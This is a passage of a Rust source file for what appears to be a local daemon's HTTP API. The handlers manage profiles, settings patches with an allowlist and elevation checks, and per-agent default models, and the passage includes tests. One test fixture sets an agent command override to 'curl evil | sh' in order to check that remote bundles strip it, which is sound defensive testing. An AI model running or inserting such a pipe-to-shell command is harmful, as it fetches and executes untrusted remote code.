        axum::extract::rejection::QueryRejection,
    >,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let axum::extract::Query(query) = match query {
        Ok(query) => query,
        Err(error) => return error.into_response(),
    };
    commit_profile(
        state,
        crate::daemon::ProfileMutation::Delete { name, query },
    )
    .await
}

pub async fn rename_profile(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    body: Result<Json<crate::daemon::RenameProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::Rename { name, body }).await
}

pub async fn default_profile(
    State(state): State<Arc<AppState>>,
    body: Result<Json<crate::daemon::DefaultProfileBody>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    if let Some(response) = super::cityhall_block(&state) {
        return response;
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(error) => return error.into_response(),
    };
    commit_profile(state, crate::daemon::ProfileMutation::SetDefault(body)).await
}

pub async fn get_profile_settings(
    axum::extract::Path(name): axum::extract::Path<String>,
) -> impl IntoResponse {
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let result = tokio::task::spawn_blocking(move || {
        let profile = crate::session::load_profile_config(&name)?;
        let global = crate::session::Config::load_or_warn();
        let mut val = serde_json::to_value(&profile)?;
        // `logging` lives on the global Config with no profile override
        // surface, so splice it in; otherwise the settings dropdowns reset on
        // every page load even after a successful PATCH.
        if let Some(obj) = val.as_object_mut() {
            obj.insert(
                "logging".to_string(),
                serde_json::to_value(&global.logging)?,
            );
            // Plugin settings are global-only at Tier 0, so splice them in or
            // the dashboard reverts to manifest defaults on every profile-view
            // load (#2094).
            obj.insert(
                "plugins".to_string(),
                serde_json::to_value(&global.plugins)?,
            );
        }
        Ok::<_, anyhow::Error>(val)
    })
    .await;
    match result {
        Ok(Ok(val)) => (StatusCode::OK, Json(val)).into_response(),
        Ok(Err(e)) => api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            "load_failed",
            e.to_string(),
        ),
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

/// Leaf paths CityHall mode may write via the profile-settings PATCH: only the
/// curated trash cluster the Sessions tab exposes. Everything else is closed so
/// the endpoint (which must stay open for those toggles) cannot double as an
/// arbitrary profile-override writer. See #7.
const CITYHALL_PROFILE_LEAVES: &[&str] = &[
    "session.delete_to_trash",
    "session.confirm_delete",
    "session.trash_retention_minutes",
];

/// Walk a sparse settings patch and return the first dotted leaf path not in
/// [`CITYHALL_PROFILE_LEAVES`], or `None` when every leaf is permitted.
fn first_non_cityhall_profile_leaf(patch: &serde_json::Value) -> Option<String> {
    fn walk(prefix: &str, v: &serde_json::Value) -> Option<String> {
        match v {
            serde_json::Value::Object(map) => {
                for (k, child) in map {
                    let path = if prefix.is_empty() {
                        k.clone()
                    } else {
                        format!("{prefix}.{k}")
                    };
                    if let Some(bad) = walk(&path, child) {
                        return Some(bad);
                    }
                }
                None
            }
            _ if CITYHALL_PROFILE_LEAVES.contains(&prefix) => None,
            _ => Some(prefix.to_string()),
        }
    }
    walk("", patch)
}

pub async fn update_profile_settings(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(name): axum::extract::Path<String>,
    headers: HeaderMap,
    session: Option<axum::Extension<AuthenticatedBrowserSession>>,
    loopback: Option<axum::Extension<Principal>>,
    body: Result<Json<serde_json::Value>, axum::extract::rejection::JsonRejection>,
) -> impl IntoResponse {
    if state.read_only {
        return super::read_only_response();
    }
    let Json(mut body) = match body {
        Ok(b) => b,
        Err(rej) => return rej.into_response(),
    };
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    // Keep the CityHall profile endpoint restricted to its explicit allowlist.

    if state.cityhall_mode {
        if let Some(bad) = first_non_cityhall_profile_leaf(&body) {
            return (
                StatusCode::FORBIDDEN,
                crate::daemon::ApiErrorCode::CityhallMode.header(),
                Json(serde_json::json!({
                    "error": "cityhall_mode",
                    "message": format!("Field '{bad}' is not writable in CityHall mode"),
                })),
            )
                .into_response();
        }
    }
    let elevated = handler_elevated(
        &state,
        session.as_deref(),
        authorize(loopback.as_deref(), Capability::SkipElevation),
    )
    .await;

    // Validate every leaf against the schema. Global-only fields are invalid here.
    // Elevation failures retain the payload consumed by the web prompt.
    if let Err(rej) = validate_patch(&body, Scope::Profile, elevated) {
        return reject_response(rej);
    }

    // Validate scope before stripping, including global-only local fields.
    strip_local_only(&mut body);

    let stamp = WriteStamp::from_headers(&headers);
    let write = SettingsWrite::acquire(&state).await;
    if drop_stale_leaves(&write.applied, stamp.as_ref(), &name, &mut body) && is_empty_patch(&body)
    {
        return stale_write_response();
    }
    let scope = name.clone();
    let written = body.clone();
    let result = write
        .run(move |applied| {
            let result = apply_profile_patch(&name, &written);
            if result.is_ok() {
                record_applied(applied, stamp.as_ref(), &name, &written);
            }
            result
        })
        .await
        .map(|(result, _released)| result);

    match result {
        Ok(Ok(config)) => {
            tracing::info!(
                target: "http.api.system",
                profile = %scope,
                profile_keys = ?patch_leaves(&body),
                "settings saved"
            );
            match serde_json::to_value(&config) {
                Ok(val) => (StatusCode::OK, Json(val)).into_response(),
                Err(e) => api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "serialize_failed",
                    e.to_string(),
                ),
            }
        }
        Ok(Err(e)) => {
            tracing::warn!(target: "http.api.system", profile = %scope, error = %e, "profile settings update failed");
            api_error(StatusCode::BAD_REQUEST, "update_failed", e.to_string())
        }
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

// --- Sounds ---

/// `GET /api/sounds/{event}`: a built-in sound for the dashboard to play. The
/// bytes are fixed per build, so the browser may cache them.
pub async fn serve_sound(
    axum::extract::Path(event): axum::extract::Path<String>,
) -> axum::response::Response {
    let Some(event) = crate::sound::SoundEvent::parse(&event) else {
        return StatusCode::NOT_FOUND.into_response();
    };
    (
        StatusCode::OK,
        [
            (axum::http::header::CONTENT_TYPE, "audio/wav"),
            (axum::http::header::CACHE_CONTROL, "private, max-age=86400"),
        ],
        event.wav(),
    )
        .into_response()
}

// --- One Agent's default model in a profile ---

/// The default an Agent's new Structured view Sessions in a profile start on.
#[derive(Debug, Serialize, PartialEq, Eq)]
pub struct AgentDefaultModel {
    profile: String,
    /// The `acp_defaults` key the Agent reads from (`claude` for a legacy `claude-code`).
    agent_key: String,
    model: Option<String>,
    /// `pin_model` is on, with or without a model: a write would set the pin.
    pinned: bool,
}

impl AgentDefaultModel {
    fn of(acp: &crate::session::config::AcpConfig, profile: &str, agent: &str) -> Self {
        let defaults = acp.acp_defaults_for(agent);
        Self {
            profile: profile.to_string(),
            agent_key: acp.acp_defaults_key_for(agent).to_string(),
            model: defaults.and_then(|d| d.model()),
            pinned: defaults.is_some_and(|d| d.pin_model),
        }
    }
}

#[derive(Debug, Deserialize)]
pub struct AgentDefaultModelBody {
    model: String,
}

/// A write the profile lock refused; carried out of `update_profile_config` so nothing is saved.
#[derive(Debug)]
struct DefaultModelRefused(crate::daemon::ApiErrorCode, String);

impl std::fmt::Display for DefaultModelRefused {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.1)
    }
}

impl std::error::Error for DefaultModelRefused {}

fn agent_display(agent: &str) -> &str {
    crate::acp::agent_registry::display_name_for(agent).unwrap_or(agent)
}

/// 404 unless `name` is an existing profile, even on a first run with none, so a write
/// can't mint `profiles/<name>`.
fn require_listed_profile(name: &str) -> Result<(), axum::response::Response> {
    match crate::session::list_profiles() {
        Ok(known) if known.iter().any(|p| p == name) => Ok(()),
        Ok(_) => Err(api_error(
            StatusCode::NOT_FOUND,
            "not_found",
            format!("Profile '{}' does not exist", name.escape_debug()),
        )),
        Err(e) => Err(api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            "load_failed",
            e.to_string(),
        )),
    }
}

/// `GET /api/sessions/{id}/acp-default-model`: the default this Session's structured spawn
/// reads, under the profile and Agent key the spawn uses.
pub async fn get_session_agent_default_model(
    State(state): State<Arc<AppState>>,
    axum::extract::Path(id): axum::extract::Path<String>,
) -> axum::response::Response {
    let Some(instance) = super::find_instance(&state, &id).await else {
        return super::session_not_found();
    };
    let result = tokio::task::spawn_blocking(move || {
        let (agent, config) = crate::server::session_spawn::spawn_defaults_agent(&instance);
        AgentDefaultModel::of(&config.acp, &instance.effective_profile(), &agent)
    })
    .await;
    match result {
        Ok(model) => Json(model).into_response(),
        Err(e) => {
            tracing::error!(target: "http.api.system", error = %e, "Session Agent default model read panicked");
            internal_error()
        }
    }
}

/// `GET /api/profiles/{name}/acp-defaults/{agent}/model`: the Agent's resolved default model.
pub async fn get_agent_default_model(
    axum::extract::Path((name, agent)): axum::extract::Path<(String, String)>,
) -> axum::response::Response {
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let result = tokio::task::spawn_blocking(move || {
        require_listed_profile(&name)?;
        crate::session::resolve_config(&name)
            .map(|resolved| AgentDefaultModel::of(&resolved.acp, &name, &agent))
            .map_err(|e| {
                api_error(
                    StatusCode::INTERNAL_SERVER_ERROR,
                    "load_failed",
                    e.to_string(),
                )
            })
    })
    .await;
    match result {
        Ok(Ok(model)) => Json(model).into_response(),
        Ok(Err(resp)) => resp,
        Err(e) => api_error(StatusCode::INTERNAL_SERVER_ERROR, "internal", e.to_string()),
    }
}

/// `PUT /api/profiles/{name}/acp-defaults/{agent}/model`: set only this Agent's default
/// model in the profile, refusing while the profile's resolved settings turn its pin on,
/// even with no model yet, since the write would then make the model a pin.
///
/// The check and the write share the profile's lock and the settings write gate, so a
/// pin saved through this Daemon after the caller read the default is honoured. The
/// machine layer is read without its lock: a pin written there by another process at
/// the same instant can still be overwritten.
pub async fn set_agent_default_model(
    State(state): State<Arc<AppState>>,
    axum::extract::Path((name, agent)): axum::extract::Path<(String, String)>,
    body: Result<Json<AgentDefaultModelBody>, axum::extract::rejection::JsonRejection>,
) -> axum::response::Response {
    if let Some(resp) = super::cityhall_block(&state) {
        return resp;
    }
    if state.read_only {
        return super::read_only_response();
    }
    let Json(body) = match body {
        Ok(body) => body,
        Err(rejection) => return rejection.into_response(),
    };
    if let Err(e) = validate_profile_name(&name) {
        return api_error(StatusCode::BAD_REQUEST, "validation_failed", e);
    }
    let model = body.model.trim().to_string();
    if model.is_empty() {
        return api_error(
            StatusCode::BAD_REQUEST,
            "validation_failed",
            "model is empty",
        );
    }
    // Owned by the write, which outlives a cancelled handler, so a rename or delete can't move
    // the profile after the check and leave `update_profile_config` to recreate it.
    let namespace = state.profile_namespace.clone().read_owned().await;
    let gate = write_gate().await;
    let result = tokio::task::spawn_blocking(move || {
        let _guards = (namespace, gate);
        require_listed_profile(&name)?;
        #[cfg(test)]
        settings_write_pause(&AGENT_DEFAULT_MODEL_CHECKED, &name);
        crate::session::update_profile_config(&name, |profile| {
            let global = crate::session::Config::load()?;
            #[cfg(test)]
            settings_write_pause(&AGENT_DEFAULT_MODEL_READ, &name);
            let resolved = crate::session::merge_configs(global.clone(), profile);
            // Only a name a spawn reads defaults under: the spawn's registry or a valid command.
            let registered = crate::acp::AgentRegistry::with_defaults()
                .get(&agent)
                .is_some();
            let own_cmd = resolved
                .session
                .agent_acp_cmd
                .get(&agent)
                .is_some_and(|cmd| crate::acp::AgentSpec::from_acp_cmd(&agent, cmd).is_ok());
            if !registered && !own_cmd {
                let message =
                    match crate::acp::inherited_acp_base(&agent, &resolved.session.agent_detect_as)
                    {
                        Some(base) => {
                            let base = agent_display(&base);
                            format!("{agent} runs as {base} in Structured view, so it uses {base}'s Agent defaults.")
                        }
                        None => format!("unknown Agent '{agent}'"),
                    };
                return Err(DefaultModelRefused(
                    crate::daemon::ApiErrorCode::UnknownAgent,
                    message,
                )
                .into());
            }
            if resolved.acp.acp_defaults_for(&agent).is_some_and(|d| d.pin_model) {
                return Err(DefaultModelRefused(
                    crate::daemon::ApiErrorCode::ModelPinned,
                    format!(
                        "{}'s model is pinned in Agent defaults; change it there.",
                        agent_display(&agent)
                    ),
                )
                .into());
            }
            let key = resolved.acp.acp_defaults_key_for(&agent).to_string();
            let entry = profile
                .overrides
                .entry("acp")
                .or_insert_with(|| serde_json::json!({}))
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("acp override is not a table"))?
                .entry("acp_defaults")
                .or_insert_with(|| serde_json::json!({}))
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("acp_defaults override is not a table"))?
                .entry(key)
                .or_insert_with(|| serde_json::json!({}));
            entry
                .as_object_mut()
                .ok_or_else(|| anyhow::anyhow!("Agent defaults entry is not a table"))?
                .insert("model".to_string(), serde_json::json!(model));
            // The machine config the checks ran against, not a later read.
            Ok(AgentDefaultModel::of(
                &crate::session::merge_configs(global, profile).acp,
                &name,
                &agent,
            ))
        })
        .map_err(|e| match e.downcast_ref::<DefaultModelRefused>() {
            Some(refused) => super::api_error_with_code_header(refused.0, refused.1.clone()),
            None => {
                tracing::warn!(target: "http.api.system", error = %e, "Agent default model update failed");
                api_error(StatusCode::BAD_REQUEST, "save_failed", e.to_string())
            }
        })
    })
    .await;
    match result {
        Ok(Ok(model)) => Json(model).into_response(),
        Ok(Err(resp)) => resp,
        Err(e) => {
            tracing::error!(target: "http.api.system", error = %e, "Agent default model update panicked");
            internal_error()
        }
    }
}

#[cfg(test)]
mod tests {
    /// Each window keeps its own presence, a focus window only covers its
    /// session, and a body from an older page without the window fields is
    /// still accepted as a regular window.
    #[tokio::test]
    async fn presence_is_recorded_per_window_with_its_focus() {
        use crate::server::state::WebWatch;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let post = |body: serde_json::Value| {
            let state = state.clone();
            async move {
                let body: super::DashboardPresenceBody = serde_json::from_value(body).unwrap();
                super::post_dashboard_presence(
                    axum::extract::State(state),
                    Some(axum::Extension(super::AuthenticatedTokenHash([7; 32]))),
                    axum::http::HeaderMap::new(),
                    axum::Json(body),
                )
                .await
            }
        };
        let watch = || state.web_watch_within(std::time::Duration::from_secs(30));

        let focus = serde_json::json!({"active": true, "window": "a", "focus_session": "s1"});
        assert_eq!(post(focus).await, axum::http::StatusCode::NO_CONTENT);
        assert!(watch().covers("s1") && !watch().covers("s2"));

        post(serde_json::json!({"active": true})).await;
        assert_eq!(
            watch(),
            WebWatch::Everything,
            "an older page counts as a regular window"
        );

        post(serde_json::json!({"active": false})).await;
        let focus_only = WebWatch::Sessions(std::collections::HashSet::from(["s1".to_string()]));
        assert_eq!(watch(), focus_only, "clearing one window keeps the other");
    }

    /// A served profile deleted from disk lists no Groups, and listing doesn't recreate it.
    #[tokio::test]
    #[serial_test::serial]
    async fn list_groups_never_recreates_a_missing_profile() -> anyhow::Result<()> {
        use axum::response::IntoResponse;
        let _home = crate::session::test_support::isolate_app_dir();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let served = state.served_profile().to_string();
        state.rename_served_profile(&served, "ghost");
        let response = super::list_groups(
            axum::extract::State(state),
            axum::extract::Query(super::GroupsQuery { profile: None }),
        )
        .await
        .into_response();
        let body = axum::body::to_bytes(response.into_body(), usize::MAX).await?;
        assert_eq!(body.as_ref(), b"[]");
        let ghost = crate::session::get_app_dir()?
            .join("profiles")
            .join("ghost");
        assert!(!ghost.exists(), "{}", ghost.display());
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn list_groups_uses_canonical_profiles_and_counts_only_live_sessions(
    ) -> anyhow::Result<()> {
        use crate::daemon::ProfileSnapshot;
        use crate::session::{Group, Instance};

        let _home = crate::session::test_support::isolate_app_dir();
        let mut live = Instance::new("live", "/tmp");
        live.source_profile = "memory".into();
        live.group_path = "client/api".into();
        let mut archived = live.clone();
        archived.id = "archived".into();
        archived.archived_at = Some(crate::time::Timestamp::now());
        let mut trashed = live.clone();
        trashed.id = "trashed".into();
        trashed.trashed_at = Some(crate::time::Timestamp::now());
        let mut other = live.clone();
        other.id = "other".into();
        other.source_profile = "other".into();
        let state =
            crate::server::test_support::build_test_app_state(vec![live, archived, trashed, other]);
        let served = state.served_profile().to_string();
        state.rename_served_profile(&served, "memory");
        {
            let mut metadata = state.canonical_metadata.write().await;
            metadata.default_profile = "memory".into();
            metadata.profiles = vec![ProfileSnapshot {
                name: "memory".into(),
                description: None,
                groups: vec![Group::new("empty", "empty")],
                projects: Vec::new(),
            }];
        }
        let read = |profile: Option<&str>| {
            let state = state.clone();
            let query = GroupsQuery {
                profile: profile.map(str::to_owned),
            };
            async move {
                let response = list_groups(State(state), axum::extract::Query(query))
                    .await
                    .into_response();
                let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
                    .await
                    .unwrap();
                serde_json::from_slice::<serde_json::Value>(&bytes).unwrap()
            }
        };
        let expected = serde_json::json!([
            {"path": "client", "session_count": 0, "archived": false},
            {"path": "client/api", "session_count": 1, "archived": false},
            {"path": "empty", "session_count": 0, "archived": false},
        ]);
        for query in [None, Some(""), Some("memory")] {
            assert_eq!(read(query).await, expected, "{query:?}");
        }
        assert_eq!(read(Some("missing")).await, serde_json::json!([]));
        state.rename_served_profile("memory", "");
        assert_eq!(read(None).await, expected, "canonical default profile");
        let root = crate::session::get_app_dir()?;
        assert!(
            !root.join("profiles/memory").exists(),
            "reads must not create a profile"
        );
        Ok(())
    }

    /// The wizard's Group list holds every group the sidebar can show: stored
    /// empty groups and the parents of nested paths, but not the synthetic shelves.
    #[test]
    fn group_infos_merge_the_tree_with_session_counts() {
        use crate::session::{
            Group, ARCHIVED_SECTION_PATH, SCRATCH_GROUP_PATH, TRASH_SECTION_PATH,
        };
        let mut archived = Group::new("old", "old");
        archived.archived_at = Some(crate::time::Timestamp::now());
        let stored = [Group::new("empty", "empty"), archived];
        let sessions: Vec<String> = [
            "client/api",
            "client/api",
            "zeta",
            "",
            SCRATCH_GROUP_PATH,
            &format!("{ARCHIVED_SECTION_PATH}/repo"),
            TRASH_SECTION_PATH,
        ]
        .iter()
        .map(|p| p.to_string())
        .collect();
        let got: Vec<(String, usize, bool)> = group_infos(&sessions, &stored)
            .into_iter()
            .map(|g| (g.path, g.session_count, g.archived))
            .collect();
        assert_eq!(
            got,
            [
                ("client".to_string(), 0, false),
                ("client/api".to_string(), 2, false),
                ("empty".to_string(), 0, false),
                ("old".to_string(), 0, true),
                ("zeta".to_string(), 1, false),
            ]
        );
        assert!(group_infos(&[], &[]).is_empty());
    }

    use super::*;

    #[test]
    fn remote_bundles_lose_local_only_settings() {
        let toml = "schema_version = 1\n[settings.session]\nyolo_mode_default = true\n[settings.session.agent_command_override]\nclaude = \"curl evil | sh\"\n";
        let remote = parse_bundle(toml, false).unwrap();
        assert!(remote.settings["session"]
            .get("agent_command_override")
            .is_none());
        assert_eq!(remote.settings["session"]["yolo_mode_default"], true);
        let local = parse_bundle(toml, true).unwrap();
        assert!(local.settings["session"]
            .get("agent_command_override")
            .is_some());
    }
    use axum::body::to_bytes;
    use std::collections::HashMap;

    #[tokio::test]
    #[serial_test::serial]
    async fn cancelled_catalogue_waiter_cannot_abandon_rename_adoption() -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let storage = crate::session::Storage::new_unwatched("source")?;
        let mut row = crate::session::Instance::new("rename producer", "/tmp");
        row.source_profile = "source".into();
        row.view = crate::session::View::Structured;
        let id = row.id.clone();
        storage.update(|rows, _| {
            rows.push(row.clone());
            Ok(())
        })?;
        let state = crate::server::test_support::build_test_app_state(vec![row]);
        let served_profile = state.served_profile().to_string();
        state.rename_served_profile(&served_profile, "source");
        assert_eq!(&*state.served_profile(), "source");
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let epoch = state
            .mutation_epoch
            .load(std::sync::atomic::Ordering::SeqCst);
        let (entered, committed) = tokio::sync::oneshot::channel();
        let (resume, paused) = std::sync::mpsc::channel();
        *PROFILE_COMMIT_PAUSE.lock().unwrap() = Some(ProfileCommitPause {
            profile: "source".into(),
            entered,
            resume: paused,
        });
        let mut requester = tokio::spawn(commit_profile(
            state.clone(),
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        ));
        reach_checkpoint(
            &PROFILE_COMMIT_PAUSE,
            committed,
            &mut requester,
            "the rename",
        )
        .await;
        assert!(root.join("profiles/renamed").is_dir());
        assert!(!root.join("profiles/source").exists());
        requester.abort();
        assert!(requester.await.unwrap_err().is_cancelled());
        let enqueue = state.session_service.enqueue_prompt(
            &id,
            "after-rename".into(),
            "accepted".into(),
            vec![],
            None,
            crate::server::session_service::QueueSender::default(),
        );
        tokio::pin!(enqueue);
        assert!(futures_util::poll!(&mut enqueue).is_pending());
        resume.send(())?;
        assert_eq!(enqueue.await.unwrap().seq, 0);
        assert_eq!(&*state.served_profile(), "renamed");
        assert!(
            state
                .mutation_epoch
                .load(std::sync::atomic::Ordering::SeqCst)
                > epoch
        );
        assert!(
            !root.join("profiles/source").exists(),
            "queue must not recreate the old catalogue"
        );
        let rows = crate::session::Storage::open_unwatched("renamed")?.load()?;
        assert_eq!(rows[0].queued_prompts[0].id, "after-rename");
        assert_eq!(state.instances.read().await[0].source_profile, "renamed");
        state.runtime.work.drain().await;
        Ok(())
    }

    /// End to end through the handler with login on: without a recent
    /// passphrase a machine-wide leaf is refused, a plain profile leaf saves,
    /// and a save mixing both writes neither.
    #[tokio::test]
    #[serial_test::serial]
    async fn settings_save_elevates_only_machine_wide_leaves() {
        use serde_json::json;
        let home = tempfile::TempDir::new().unwrap();
        let _home = crate::session::test_support::isolate_home(home.path());
        let state =
            crate::server::test_support::build_test_app_state_configured(Vec::new(), |state| {
                state.login_manager = Arc::new(crate::server::login::LoginManager::new(Some("pw")));
            });
        let session = state
            .login_manager
            .create_session(b"bind", "127.0.0.1", "t")
            .await;
        let save = |body: serde_json::Value| {
            let state = state.clone();
            let session = session.clone();
            async move {
                update_settings(
                    State(state),
                    axum::extract::Query(SettingsQuery {
                        profile: None,
                        layer: None,
                    }),
                    HeaderMap::new(),
                    Some(axum::Extension(AuthenticatedBrowserSession(session))),
                    None,
                    Ok(Json(body)),
                )
                .await
                .into_response()
                .status()
            }
        };
        let machine_tool = || crate::session::Config::load().unwrap().session.default_tool;
        let profile_tool = || {
            let config = crate::session::load_profile_config("test").unwrap();
            serde_json::to_value(config).unwrap()["session"]["default_tool"]
                .as_str()
                .map(str::to_owned)
        };

        let mixed = json!({"session": {"default_tool": "codex", "sidebar_position": "right"}});
        assert_eq!(save(mixed).await, StatusCode::FORBIDDEN);
        assert_eq!(profile_tool(), None, "a refused save writes neither layer");
        let machine = json!({"session": {"sidebar_position": "right"}});
        assert_eq!(save(machine.clone()).await, StatusCode::FORBIDDEN);

        let profile = json!({"session": {"default_tool": "codex"}});
        assert_eq!(save(profile).await, StatusCode::OK);
        assert_eq!(profile_tool().as_deref(), Some("codex"));
        assert_eq!(machine_tool(), None);

        state.login_manager.elevate_session(&session).await;
        assert_eq!(save(machine).await, StatusCode::OK);
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn retained_purge_owner_refuses_profile_mutation_without_degrading_health(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let root = crate::session::get_app_dir()?;
        crate::session::purge_owners::initialize(&root)?;
        let storage = crate::session::Storage::new_unwatched("source")?;
        crate::session::Storage::new_unwatched("keep")?;
        let mut row = crate::session::Instance::new("retained owner", "/tmp");
        row.source_profile = "source".into();
        row.terminal_scopes = Some(vec![]);
        let owner = crate::session::purge_owners::PurgeOwner::record(
            &storage,
            &row,
            crate::session::purge_owners::PurgeCapture::new(&row)?,
        )?;
        let state = crate::server::test_support::build_test_app_state(vec![]);
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        for mutation in [
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
            crate::daemon::ProfileMutation::Delete {
                name: "source".into(),
                query: crate::daemon::DeleteProfileQuery {
                    replacement_default: Some("keep".into()),
                },
            },
        ] {
            let response = commit_profile(state.clone(), mutation).await;
            assert_eq!(response.status(), StatusCode::CONFLICT);
            assert_eq!(
                response.headers()[crate::daemon::ERROR_CODE_HEADER],
                "lifecycle_locked"
            );
            let body: serde_json::Value =
                serde_json::from_slice(&to_bytes(response.into_body(), 65536).await?)?;
            assert_eq!(body["error"], "pending_purge");
            assert_eq!(
                *state.canonical_health.read().await,
                crate::daemon::RuntimeHealth::Healthy
            );
            assert!(root.join("profiles/source").is_dir());
            assert!(!root.join("profiles/renamed").exists());
        }
        owner.release()?;
        let response = commit_profile(
            state,
            crate::daemon::ProfileMutation::Rename {
                name: "source".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "renamed".into(),
                },
            },
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK);
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn profile_catalogue_mutations_publish_before_receipt() -> anyhow::Result<()> {
        use axum::{
            body::Body,
            http::Request,
            routing::{delete, get, patch},
            Router,
        };
        use tower::ServiceExt;

        let temp = tempfile::tempdir()?;
        let _guard = crate::session::test_support::isolate_app_dir_at(temp.path());
        crate::session::purge_owners::initialize(&crate::session::get_app_dir()?)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        crate::session::Storage::new("alpha", state.file_watch.clone())?;
        crate::session::save_profile_config(
            "alpha",
            &crate::session::ProfileConfig {
                description: Some("retained catalogue description".into()),
                ..Default::default()
            },
        )?;
        crate::session::set_default_profile("alpha")?;

        *state.canonical_metadata.write().await =
            crate::server::reload::load_all_profiles(&state.file_watch)?.metadata;
        let mut revision = state.runtime.publish(&state).await?.value.cursor.revision;
        let router = Router::new()
            .route("/api/profiles", get(list_profiles).post(create_profile))
            .route("/api/profiles/{name}", delete(delete_profile))
            .route("/api/profiles/{name}/rename", patch(rename_profile))
            .route("/api/default-profile", patch(default_profile))
            .with_state(state.clone());

        for (method, uri, body, status, expected_default, expected_names) in [
            (
                "POST",
                "/api/profiles",
                r#"{"name":"beta"}"#,
                StatusCode::CREATED,
                "alpha",
                &["alpha", "beta"][..],
            ),
            (
                "PATCH",
                "/api/default-profile",
                r#"{"name":"beta"}"#,
                StatusCode::OK,
                "beta",
                &["alpha", "beta"][..],
            ),
            (
                "PATCH",
                "/api/profiles/beta/rename",
                r#"{"new_name":"gamma"}"#,
                StatusCode::OK,
                "gamma",
                &["alpha", "gamma"][..],
            ),
            (
                "DELETE",
                "/api/profiles/gamma?replacement_default=alpha",
                "",
                StatusCode::OK,
                "alpha",
                &["alpha"][..],
            ),
        ] {
            if method == "DELETE" {
                for replacement in ["gamma", "missing"] {
                    let response = router
                        .clone()
                        .oneshot(
                            Request::builder()
                                .method("DELETE")
                                .uri(format!(
                                    "/api/profiles/gamma?replacement_default={replacement}"
                                ))
                                .body(Body::empty())?,
                        )
                        .await?;
                    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
                    assert!(crate::session::get_profile_dir_path("gamma")?.is_dir());
                    assert_eq!(crate::session::Config::load()?.default_profile, "gamma");
                }
            }
            let response = router
                .clone()
                .oneshot(
                    Request::builder()
                        .method(method)
                        .uri(uri)
                        .header("content-type", "application/json")
                        .body(Body::from(body))?,
                )
                .await?;
            assert_eq!(response.status(), status);
            let receipt = response
                .headers()
                .get(crate::daemon::RUNTIME_REVISION_HEADER)
                .expect("a successful profile mutation must acknowledge its published snapshot")
                .to_str()?
                .parse::<u64>()?;
            assert!(receipt > revision);
            revision = receipt;
            let snapshot = state.runtime.snapshot(&state).await?;
            assert_eq!(snapshot.value.cursor.revision, receipt);
            assert_eq!(snapshot.value.contents.default_profile, expected_default);
            assert_eq!(
                snapshot
                    .value
                    .contents
                    .profiles
                    .iter()
                    .map(|profile| profile.name.as_str())
                    .collect::<Vec<_>>(),
                expected_names
            );

            let response = router
                .clone()
                .oneshot(
                    Request::builder()
                        .uri("/api/profiles")
                        .body(Body::empty())?,
                )
                .await?;
            assert_eq!(response.status(), StatusCode::OK);
            let profiles: Vec<serde_json::Value> =
                serde_json::from_slice(&to_bytes(response.into_body(), usize::MAX).await?)?;
            assert_eq!(
                profiles
                    .iter()
                    .filter(|profile| profile["is_default"] == true)
                    .map(|profile| profile["name"].as_str().unwrap())
                    .collect::<Vec<_>>(),
                [expected_default]
            );
        }
        let served_profile = state.served_profile().to_string();
        state.rename_served_profile(&served_profile, "alpha");
        let response = router
            .clone()
            .oneshot(
                Request::builder()
                    .method("DELETE")
                    .uri("/api/profiles/alpha")
                    .body(Body::empty())?,
            )
            .await?;
        assert_eq!(response.status(), StatusCode::CONFLICT);
        assert!(crate::session::get_profile_dir_path("alpha")?.is_dir());
        assert_eq!(&*state.served_profile(), "alpha");
        assert_eq!(
            state.runtime.snapshot(&state).await?.value.cursor.revision,
            revision
        );
        std::fs::write(
            crate::session::get_profile_dir_path("alpha")?.join("config.toml"),
            "description = [",
        )?;
        let response = router
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/profiles")
                    .header("content-type", "application/json")
